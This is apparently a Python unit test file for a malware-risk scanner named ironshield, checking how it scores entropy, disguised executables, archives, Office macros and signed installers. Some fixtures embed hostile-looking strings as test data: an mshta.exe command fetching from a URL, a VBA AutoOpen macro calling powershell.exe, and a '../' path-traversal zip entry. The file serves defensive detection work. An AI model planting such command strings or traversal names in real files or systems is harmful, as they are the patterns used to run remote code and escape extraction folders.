from __future__ import annotations

import io
import random
import struct
import tempfile
import unittest
import zipfile
import zlib
from pathlib import Path

from ironshield.cache import ScanCache
from ironshield.evaluation import fixture_bytes
from ironshield.file_formats import recognize_format
from ironshield.models import DetectionReason, ScanFinding
from ironshield.scanner import ArchiveLimits, MalwareRiskScanner, ScannerConfig
from ironshield.scoring import ScoreContext, apply_scoring_policy
from ironshield.signature import SignatureInfo
from test_static_analysis import build_pe


def png_fixture():
    def chunk(kind, data):
        return struct.pack(">I", len(data)) + kind + data + struct.pack(">I", zlib.crc32(kind + data))
    ihdr = struct.pack(">IIBBBBB", 64, 64, 8, 2, 0, 0, 0)
    rng = random.Random(42)
    pixels = b"".join(b"\x00" + rng.randbytes(64 * 3) for _ in range(64))
    return b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", ihdr) + chunk(b"IDAT", zlib.compress(pixels)) + chunk(b"IEND", b"")


def zip_fixture(name, data):
    stream = io.BytesIO()
    with zipfile.ZipFile(stream, "w", zipfile.ZIP_DEFLATED) as archive:
        archive.writestr(name, data)
    return stream.getvalue()


class ScoringContextTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name)

    def scanner(self, **options):
        return MalwareRiskScanner(ScannerConfig(use_signature_check=False, cache_enabled=False,
                                               suspicious_path_markers=(), **options),
                                  cache=ScanCache(self.root / "unused.json"))

    def test_recognized_png_entropy_is_context_but_raw_reason_is_retained(self):
        finding = self.scanner().scan_bytes(png_fixture(), "image.png", "image.png")
        self.assertIn("high_entropy", {r.code for r in finding.reasons})
        self.assertEqual(finding.raw_score, 20)
        self.assertEqual(finding.risk_score, 0)
        self.assertIn("expected_compression", {a.code for a in finding.score_adjustments})
        self.assertEqual(finding.file_profile["content_format"], "png")

    def test_downloaded_recognized_compression_does_not_stack_entropy_points(self):
        reasons = [DetectionReason("high_entropy", "Entropy", "", 20),
                   DetectionReason("internet_downloaded", "Origin", "", 20)]
        score = apply_scoring_policy(reasons, context=ScoreContext(file_profile={"expected_compression": True, "content_format": "png"}))
        self.assertEqual((score.raw_score, score.final_score), (40, 20))

    def test_filename_alone_does_not_reduce_random_bytes(self):
        data = random.Random(8).randbytes(8192)
        for name in ("image.png", "image.jpg", "unknown.rbxm", "unknown.bin"):
            finding = self.scanner().scan_bytes(data, name, name)
            self.assertEqual(finding.risk_score, 20)
            self.assertFalse(finding.file_profile["expected_compression"])

    def test_corrupt_or_short_png_header_does_not_qualify(self):
        data = bytearray(png_fixture())
        data[29] ^= 1
        self.assertIsNone(recognize_format(data))
        self.assertIsNone(recognize_format(b"\x89PNG\r\n\x1a\n"))

    def test_jfif_requires_structured_header_not_just_soi_magic(self):
        header = b"\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x02\x00\x00\x01\x00\x01\x00\x00"
        data = header + random.Random(4).randbytes(8192)
        self.assertEqual(recognize_format(data), "jpeg_jfif")
        self.assertIsNone(recognize_format(b"\xff\xd8\xff" + b"x" * 100))
        self.assertEqual(self.scanner().scan_bytes(data, "image.jpg", "image.jpg").risk_score, 0)

    def test_executable_disguised_as_image_retains_warning(self):
        finding = self.scanner().scan_bytes(build_pe(high_entropy=True), "photo.jpg", "photo.jpg")
        self.assertIn("file_type_mismatch", {r.code for r in finding.reasons})
        self.assertFalse(finding.file_profile["expected_compression"])
        self.assertGreaterEqual(finding.risk_score, 25)

    def test_compressed_format_cannot_suppress_embedded_command_evidence(self):
        data = png_fixture() + b"\x00mshta.exe https://example.invalid/test\x00"
        finding = self.scanner().scan_bytes(data, "image.png", "image.png")
        self.assertIn("living_off_land_chain", {r.code for r in finding.reasons})
        self.assertGreaterEqual(finding.risk_score, 30)
        self.assertNotIn("expected_compression", {a.code for a in finding.score_adjustments})

    def test_zip_header_recognition_requires_lengths_and_fields(self):
        data = zip_fixture("readme.txt", b"ordinary text")
        self.assertEqual(recognize_format(data), "zip")
        self.assertIsNone(recognize_format(data[:30]))
        self.assertIsNone(recognize_format(b"PK\x03\x04" + b"x" * 100))

    def test_zip_renamed_as_data_still_inspects_suspicious_child(self):
        data = zip_fixture("example.cmd", b"mshta.exe https://example.invalid/test")
        for name in ("bundle.zip", "bundle.bin", "document.docx"):
            finding = self.scanner().scan_bytes(data, name, name)
            self.assertTrue(finding.is_suspicious)
            self.assertIn("living_off_land_chain", {r.code for c in finding.children for r in c.reasons})

    def test_zip_disguised_as_image_retains_type_mismatch(self):
        finding = self.scanner().scan_bytes(zip_fixture("readme.txt", b"ordinary"), "photo.png", "photo.png")
        self.assertIn("file_type_mismatch", {r.code for r in finding.reasons})
        self.assertTrue(finding.is_suspicious)

    def test_macro_evidence_survives_compression_context(self):
        data = zip_fixture("word/vbaProject.bin", b"Sub AutoOpen()\nShell powershell.exe\nEnd Sub")
        finding = self.scanner().scan_bytes(data, "macro.docm", "macro.docm")
        self.assertIn("office_macro_container", {r.code for r in finding.reasons})
        self.assertGreaterEqual(finding.risk_score, 42)

    def test_inspection_limits_do_not_create_malware_points(self):
        data = zip_fixture("large.txt", b"x" * 100)
        for limits in (ArchiveLimits(max_entry_scan_size=1), ArchiveLimits(max_extracted_size=1), ArchiveLimits(max_input_size=1), ArchiveLimits(max_recursion_depth=0)):
            finding = self.scanner(archive_limits=limits).scan_bytes(data, "bundle.zip", "bundle.zip")
            self.assertEqual(finding.risk_score, 0)
            self.assertEqual(finding.inspection_status, "partial")
            self.assertFalse(finding.is_suspicious)

    def test_nested_gaps_remain_visible_without_suspicious_contents(self):
        data = fixture_bytes({"entries": [{"name": "inner.7z", "text": "unsupported"}]})
        finding = self.scanner().scan_bytes(data, "bundle.zip", "bundle.zip")
        self.assertEqual(finding.risk_score, 0)
        self.assertEqual(finding.inspection_status, "partial")
        self.assertNotIn("archive_contents", {r.code for r in finding.reasons})

    def test_encrypted_entries_are_zero_point_gaps_and_traversal_still_warns(self):
        data = bytearray(fixture_bytes({"entries": [{"name": "secret.txt", "text": "ordinary text"}]}))
        data[6] |= 1
        central = data.index(b"PK\x01\x02")
        data[central + 8] |= 1
        finding = self.scanner().scan_bytes(data, "encrypted.zip", "encrypted.zip")
        self.assertEqual(finding.risk_score, 0)
        self.assertEqual(finding.inspection_status, "partial")
        unsafe = self.scanner().scan_bytes(zip_fixture("../escape.txt", b"ordinary"), "unsafe.zip", "unsafe.zip")
        self.assertGreaterEqual(unsafe.risk_score, 25)
        self.assertIn("archive_path_traversal", {r.code for r in unsafe.reasons})

    def test_ordinary_capabilities_do_not_grant_all_signed_files_a_cap(self):
        reasons = [DetectionReason("pe_capability_imports", "Capabilities", "", 8),
                   DetectionReason("high_entropy", "Entropy", "", 20)]
        for signature, installer in (("NotSigned", True), ("Valid", False)):
            context = ScoreContext(signature_status=signature, file_profile={"valid_pe_parse": True, "installer_like": installer})
            result = apply_scoring_policy(reasons, context=context)
            self.assertEqual(result.final_score, 28)

    def test_parent_uses_child_adjusted_score(self):
        child = ScanFinding("child", "child", None, 1, "file", 30, "Medium", raw_score=90)
        self.assertEqual(apply_scoring_policy([], [child]).raw_score, 15)

    def test_valid_installer_general_capabilities_receive_existing_cap(self):
        path = self.root / "FixtureSetup.exe"
        path.write_bytes(build_pe(imports=["RegCreateKeyExW", "RegSetValueExW"], section_name=".UPX0", high_entropy=True))
        scanner = self.scanner(max_static_analysis_bytes=1024)
        scanner.config.use_signature_check = True
        class Checker:
            def check(self, path):
                return SignatureInfo(True, "Valid", "Fixture publisher")
        scanner.signature_checker = Checker()
        # Normal bounded inspection first establishes the capability/cap interaction.
        scanner.config.max_static_analysis_bytes = 5 * 1024 * 1024
        finding = scanner.scan_file(path)
        self.assertIn("pe_capability_imports", {r.code for r in finding.reasons})
        self.assertEqual(finding.risk_score, 24)
        self.assertIn("signed_installer_context_cap", {a.code for a in finding.score_adjustments})

    def test_installer_cap_never_hides_strong_evidence_or_coverage_gaps(self):
        base = [DetectionReason("high_entropy", "Entropy", "", 20), DetectionReason("pe_capability_imports", "Capabilities", "", 8)]
        context = ScoreContext(signature_status="Valid", file_profile={"valid_pe_parse": True, "installer_like": True})
        for code in ("invalid_signature", "pe_suspicious_imports", "living_off_land_chain", "file_type_mismatch"):
            result = apply_scoring_policy(base + [DetectionReason(code, code, "", 30)], context=context)
            self.assertEqual(result.final_score, result.raw_score)
        score = apply_scoring_policy(base, context=context)
        finding = ScanFinding("setup.exe", "setup.exe", None, 100, "executable", score.final_score, "Low",
                              file_profile={"inspection_recorded": True, "inspection_limits": ["Static prefix only"]})
        self.assertEqual(finding.risk_score, 24)
        self.assertEqual(finding.verdict, "Inspection limited")


if __name__ == "__main__":
    unittest.main()
